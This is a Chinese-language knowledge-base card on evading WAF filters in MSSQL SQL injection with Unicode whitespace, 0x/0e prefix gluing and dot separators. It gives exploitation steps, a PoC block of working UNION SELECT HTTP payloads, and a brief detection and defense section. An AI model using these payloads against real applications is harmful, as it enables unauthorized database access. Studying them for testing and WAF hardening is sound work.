---
id: web-generic-sqli-mssql-waf-unicode-whitespace-token-bypass
title: MSSQL 注入 WAF 绕过：Unicode 空白 U+0085/U+00A0 替代空格（附 0x/0e 前缀粘连与点号分隔）
type: scenario
domain: web
path: web/generic/sqli
technique: mssql-waf-unicode-whitespace-token-bypass
tags:
- mssql
- sql-server
- sqli
- waf-bypass
- unicode
- whitespace
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V973
  verified_at: '2026-11-20T16:30:45+08:00'
  notes: 已对照原文核对：%C2%85(U+0085 NEL)/%C2%A0(U+00A0 NBSP) 替代空格、0xunion/0eunion 前缀粘连、from.users 点号、\N 分隔的 payload 均与原文逐条一致；文章该节无配图。仅词法绕过手法，未设 affected_versions。未复现。
url: /docs/web/generic/sqli/web-generic-sqli-mssql-waf-unicode-whitespace-token-bypass/
draft: false
kb_aliases:
- '%C2%85 %C2%A0 绕过 WAF'
- Unicode 空白 MSSQL 注入
- NBSP 注入绕过
- 0xunion 0eunion
- from.users 绕过
---

## 一句话结论

当 WAF 按 ASCII 空白/注释切词拦截 MSSQL 注入时，用 Unicode 空白字符 `%C2%85`（U+0085 NEL）和 `%C2%A0`（U+00A0 NBSP）替代关键字之间的空格，T-SQL 仍能正确分词而 WAF 规则不命中；`0x`/`0e` 数字前缀粘连关键字、`from.users` 点号分隔与 `\N` 写法可作为同类补充。

## 原理

- T-SQL 词法解析器把若干 Unicode 空白与控制字符视为分隔符，而多数 WAF 只按 ASCII 空格、Tab、换行、注释符切词；请求中的 UTF-8 字节 `%C2%85`/`%C2%A0` 不被 WAF 当作分隔符，却被 SQL Server 当作关键字分隔，于是 `1%C2%85union%C2%85select%C2%A0null,...` 既绕过规则又能正常执行。
- `0x`/`0e` 前缀粘连：`0xunion`、`0eunion` 让前面的数字字面量与 `union` 在 WAF 视野中连成一个单词，SQL Server 词法则把 `0x`/`0e` 解析为数字 token、把 `union` 解析为关键字。
- `from.users`：用点号代替 from 与表名之间的空格，部分规则只匹配 `from` 后跟空白。
- `\N` 是 T-SQL 可接受的另类分隔写法（实测可用于 select 与列值之间，具体解析机制未展开），用于替换空格。
- 这些技巧只改变分隔符与词法边界，不改变查询语义；效果取决于目标 WAF 规则是否做 Unicode 归一化与数据库词法分析。

## 触发条件

- 后端为 Microsoft SQL Server；
- WAF 使用基于 ASCII 空白/注释的正则切词，未做 Unicode 归一化；
- 注入点可控制关键字之间的分隔符（GET/POST 参数均可）；
- 请求链路按原始字节透传百分号编码，不在 WAF 之后二次转码破坏字符。

## 利用步骤

1. 确认普通 `union select` 被 WAF 拦截。
2. 把关键字间空格替换为 `%C2%85`/`%C2%A0`，发送 `1%C2%85union%C2%85select%C2%A0null,@@version,null--`。
3. 若 `select…from` 仍被拦，尝试 `0eunion`/`0xunion` 前缀粘连或 `from.users` 点号分隔。
4. 结合 `\N` 等分隔写法微调，观察响应确认放行并回显。
5. 成功后按需替换 `@@version` 为目标字段或子查询。

## PoC

```http
GET /getItem?id=1%C2%85union%C2%85select%C2%A0null,@@version,null-- HTTP/1.1

GET /getItem?id=0eunion+select+null,@@version,null-- HTTP/1.1

GET /getItem?id=0xunion+select+null,@@version,null-- HTTP/1.1

GET /getItem?id=1+union+select+null,@@version,null+from.users-- HTTP/1.1

GET /getItem?id=0xunion+select\Nnull,@@version,null+from+users-- HTTP/1.1
```

## 变体与关联

- [[web-generic-sqli-mssql-scientific-notation-efrom-waf-bypass]]：同属词法边界绕过，专门用 `[0-9]Efrom` 让 from 失去分隔符；本卡侧重 Unicode 空白与 `0x`/`0e` 前缀。
- [[web-generic-sqli-mssql-safedog-0x1e-separator-bypass]]：0x1e 记录分隔符绕过安全狗，属于同类“非标准空白”。
- 变体：`%09`/`%0A`/`%0C` 等 ASCII 控制符、注释嵌套、大小写混写。
- 边界：WAF 先做 Unicode 规范化或用数据库词法解析时失效；中间件对 `%C2%85` 二次解码/转码可能破坏 payload。

## 检测与防御

- 检测：请求参数出现 `%C2%85`/`%C2%A0` 等非 ASCII 空白、`0xunion`/`0eunion`、`from.` 粘连；同一来源反复出现同类变体。
- 防御：WAF 先做 Unicode 规范化再匹配，或改用 SQL 词法分析；参数化查询根除注入；数据库错误不回显。
